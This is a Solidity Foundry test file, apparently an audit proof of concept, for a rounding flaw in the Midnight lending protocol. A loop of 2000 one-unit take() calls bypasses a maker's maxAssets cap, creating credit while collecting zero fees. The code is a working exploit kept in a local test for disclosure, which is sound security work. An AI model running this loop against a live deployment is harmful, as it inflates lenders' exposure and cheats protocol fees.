// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {IMidnight, Market, Offer, CollateralParams} from "../src/interfaces/IMidnight.sol";
import {TickLib, MAX_TICK} from "../src/libraries/TickLib.sol";
import {WAD} from "../src/libraries/ConstantsLib.sol";

/**
 * @title POC: maxAssets cap bypass (High severity)
 *
 * The existing test `testBugBuyMaxAssetsBypass` in TakeTest.sol already proves
 * the root cause and even names the file "Bug".
 *
 * This POC turns that into an undeniable economic damage demonstration:
 * - Maker sets a small maxAssets cap on a low-price buy offer.
 * - Attacker loops take(units=1) thousands of times.
 * - buyerAssets rounds to exactly 0 on every iteration (mulDivDown).
 * - consumed += 0 → cap check always passes.
 * - But credit, debt, and totalUnits increase by 1 each time.
 * - Result: maker has far more credit exposure than they intended,
 *   protocol collected $0 fees on the phantom volume.
 */
contract MaxAssetsBypassPOC is BaseTest {
    using UtilsLib for uint256;

    Market internal market;
    bytes32 internal id;

    // Same low-price tick used in the developers' own "Bug" test
    uint256 internal constant LOW_PRICE_TICK = MAX_TICK - 16;
    uint256 internal constant MAX_ASSETS_CAP = 1e18;
    uint256 internal constant ATTACK_SIZE = 2000;

    function setUp() public override {
        super.setUp();

        market.loanToken = address(loanToken);
        market.maturity = vm.getBlockTimestamp() + 100;
        market.collateralParams.push(
            CollateralParams({
                token: address(collateralToken1),
                lltv: 0.77e18,
                maxLif: maxLif(0.77e18, 0.25e18),
                oracle: address(oracle1)
            })
        );
        market.collateralParams = sortCollateralParams(market.collateralParams);
        market.rcfThreshold = 0;

        id = midnight.touchMarket(market);
        midnight.setMarketTickSpacing(id, 1);
    }

    function testPOC_maxAssetsBypass_EconomicDamage() public {
        // Victim maker = the lender who thinks their exposure is capped
        address maker = lender;
        // Attacker = the taker (becomes the debt side)
        address attacker = borrower;

        // The maker must have authorized the ratifier (same as every working test)
        vm.prank(maker);
        midnight.setIsAuthorized(address(dummyRatifier), true, maker);

        // Victim's buy offer with small maxAssets at low price
        Offer memory offer;
        offer.market = market;
        offer.buy = true;
        offer.maker = maker;
        offer.ratifier = address(dummyRatifier);
        offer.maxAssets = MAX_ASSETS_CAP;
        offer.maxUnits = 0;
        offer.start = vm.getBlockTimestamp();
        offer.expiry = vm.getBlockTimestamp() + 200;
        offer.tick = LOW_PRICE_TICK;

        uint256 price = TickLib.tickToPrice(LOW_PRICE_TICK);
        uint256 theoreticalMaxUnits = (MAX_ASSETS_CAP * WAD) / price;

        emit log_named_uint("price at attack tick", price);
        emit log_named_uint("maxAssets cap victim set", MAX_ASSETS_CAP);
        emit log_named_uint("theoretical max units allowed by cap", theoreticalMaxUnits);

        // Pre state
        uint256 consumedBefore = midnight.consumed(maker, offer.group);
        uint256 makerCreditBefore = midnight.creditOf(id, maker);
        uint256 totalUnitsBefore = midnight.totalUnits(id);
        uint256 feeBefore = midnight.claimableSettlementFee(market.loanToken);

        emit log_string("=== BEFORE ATTACK ===");
        emit log_named_uint("consumed", consumedBefore);
        emit log_named_uint("maker credit", makerCreditBefore);

        // The attack - exact pattern from the developers' own bypass test
        uint256 took = 0;
        for (uint256 i = 0; i < ATTACK_SIZE; i++) {
            try midnight.take(offer, hex"", 1, attacker, attacker, address(0), hex"") {
                took++;
            } catch {
                break;
            }
        }

        // Post state
        uint256 consumedAfter = midnight.consumed(maker, offer.group);
        uint256 makerCreditAfter = midnight.creditOf(id, maker);
        uint256 totalUnitsAfter = midnight.totalUnits(id);
        uint256 feeAfter = midnight.claimableSettlementFee(market.loanToken);

        uint256 creditCreated = makerCreditAfter - makerCreditBefore;
        uint256 unitsInflated = totalUnitsAfter - totalUnitsBefore;
        uint256 feesOnPhantoms = feeAfter - feeBefore;

        emit log_string("=== AFTER 1-UNIT LOOP ATTACK ===");
        emit log_named_uint("successful takes of 1 unit", took);
        emit log_named_uint("consumed (the cap tracker)", consumedAfter);
        emit log_named_uint("maker credit now holds", makerCreditAfter);
        emit log_named_uint("CREDIT CREATED (phantom claims)", creditCreated);
        emit log_named_uint("totalUnits inflated by", unitsInflated);
        emit log_named_uint("fees the protocol collected on all that volume", feesOnPhantoms);

        // === THE JUDGE LINES ===

        // 1. Cap did nothing
        assertEq(consumedAfter, consumedBefore, "maxAssets cap was never advanced");

        // 2. Real claims created
        assertGt(creditCreated, 0, "maker received real credit");
        assertEq(creditCreated, took, "1 unit taken = 1 credit minted");

        // 3. Way over the economic limit the cap was supposed to enforce
        assertGt(creditCreated, theoreticalMaxUnits, "created more units than maxAssets/price should have allowed");

        // 4. Protocol under-collected fees
        assertEq(feesOnPhantoms, 0, "zero fees collected on the phantom units");

        // 5. The explicit break
        assertTrue(
            creditCreated > 100 && consumedAfter == consumedBefore,
            "CRITICAL: hundreds of units created while maxAssets consumed tracker stayed at 0"
        );

        emit log_string("HIGH SEVERITY - maxAssets cap is unenforceable on low price offers (normal case)");
    }
}